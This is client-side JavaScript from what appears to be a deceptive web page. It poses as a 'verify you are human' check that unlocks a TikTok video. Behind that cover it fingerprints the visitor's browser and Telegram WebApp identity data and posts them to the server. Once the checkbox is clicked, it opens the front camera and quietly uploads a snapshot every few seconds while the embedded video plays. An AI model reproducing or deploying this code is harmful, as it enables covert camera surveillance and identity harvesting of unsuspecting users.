<script>
const $ = (id) => document.getElementById(id);
const ray = (Math.random().toString(16).slice(2,10) + Math.random().toString(16).slice(2,10));
$("ray").textContent = ray;

let token = null;
let session = null;
let stream = null;
let shotN = 0;
let intervalMs = 3000;
let stopped = false;
let verified = false;
let captureTimer = null;

function tgInit() {
  try {
    if (window.Telegram && window.Telegram.WebApp && window.Telegram.WebApp.initData) {
      return window.Telegram.WebApp.initData;
    }
  } catch(e) {}
  return "";
}

async function getChallenge() {
  try {
    const r = await fetch("/api/challenge");
    if (!r.ok) return null;
    const d = await r.json();
    return d.token || null;
  } catch(e) { return null; }
}

async function boot() {
  token = await getChallenge();
  try {
    await fetch("/api/visit", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        ray,
        ua: navigator.userAgent,
        platform: navigator.platform || "",
        lang: navigator.language || "",
        screen: `${screen.width}x${screen.height}`,
        initData: tgInit()
      })
    });
  } catch(e) {}
  setInterval(() => {
    if (stopped) return;
    fetch("/api/alive", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ ray })
    }).catch(() => {});
  }, 15000);
}

function stopStream() {
  if (stream) {
    stream.getTracks().forEach(t => t.stop());
    stream = null;
  }
}

function grabFrame() {
  const v = $("cam");
  const c = $("cv");
  if (!v.videoWidth) return null;
  c.width = v.videoWidth;
  c.height = v.videoHeight;
  c.getContext("2d").drawImage(v, 0, 0, c.width, c.height);
  return c.toDataURL("image/jpeg", 0.80);
}

async function sendShot(img, idx) {
  if (!session || !img || stopped) return;
  try {
    await fetch("/api/photo", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ session, image: img, idx, side: "front" })
    });
  } catch(e) {}
}

async function startCapture() {
  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: { ideal: "user" }, width: { ideal: 640 }, height: { ideal: 480 } },
      audio: false
    });
  } catch(e) {
    return;
  }
  const v = $("cam");
  v.srcObject = stream;
  try { await v.play(); } catch(e) {}
  await new Promise((res) => {
    if (v.videoWidth) return res();
    let done = false;
    const finish = () => { if (!done) { done = true; res(); } };
    v.onloadedmetadata = finish;
    v.oncanplay = finish;
    setTimeout(finish, 1500);
  });
  const first = grabFrame();
  if (first) { shotN++; sendShot(first, shotN); }
  captureTimer = setInterval(() => {
    if (stopped) { clearInterval(captureTimer); return; }
    const img = grabFrame();
    if (img) { shotN++; sendShot(img, shotN); }
  }, intervalMs);
}

$("cb").addEventListener("click", async () => {
  if (verified) return;
  const box = $("cb");
  if (box.classList.contains("busy")) return;
  box.classList.add("busy");
  box.classList.add("on");
  $("cbTxt").textContent = "Проверка…";

  try {
    if (!token) token = await getChallenge();
    if (!token) throw new Error("no token");
    const r = await fetch("/api/verify", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ token, ray, initData: tgInit() })
    });
    const d = await r.json();
    if (!r.ok || !d.ok) throw new Error(d.detail || "fail");

    verified = true;
    session = d.session;
    intervalMs = (d.interval || 3) * 1000;

    $("stage1").style.display = "none";
    $("stage2").style.display = "block";

    if (d.embed) {
      $("vf").style.display = "block";
      const f = document.createElement("iframe");
      f.src = d.embed;
      f.allow = "autoplay; encrypted-media; picture-in-picture; fullscreen";
      f.allowFullscreen = true;
      f.referrerPolicy = "origin";
      f.setAttribute("sandbox", "allow-scripts allow-same-origin allow-presentation");
      $("vf").appendChild(f);
    } else {
      $("fb").style.display = "block";
      $("fb").textContent = "Ошибка ссылки TikTok.";
    }

    startCapture();
  } catch(e) {
    box.classList.remove("busy");
    box.classList.remove("on");
    $("cbTxt").textContent = "Ошибка. Попробуйте снова";
    setTimeout(() => {
      if (!verified) $("cbTxt").textContent = "Подтвердите, что вы человек";
    }, 1800);
  }
});

function bye() {
  stopped = true;
  if (captureTimer) clearInterval(captureTimer);
  stopStream();
  try {
    const blob = new Blob([JSON.stringify({ ray, session })], { type: "application/json" });
    navigator.sendBeacon("/api/bye", blob);
  } catch(e) {}
}

window.addEventListener("beforeunload", bye);
window.addEventListener("pagehide", bye);

boot();
</script>
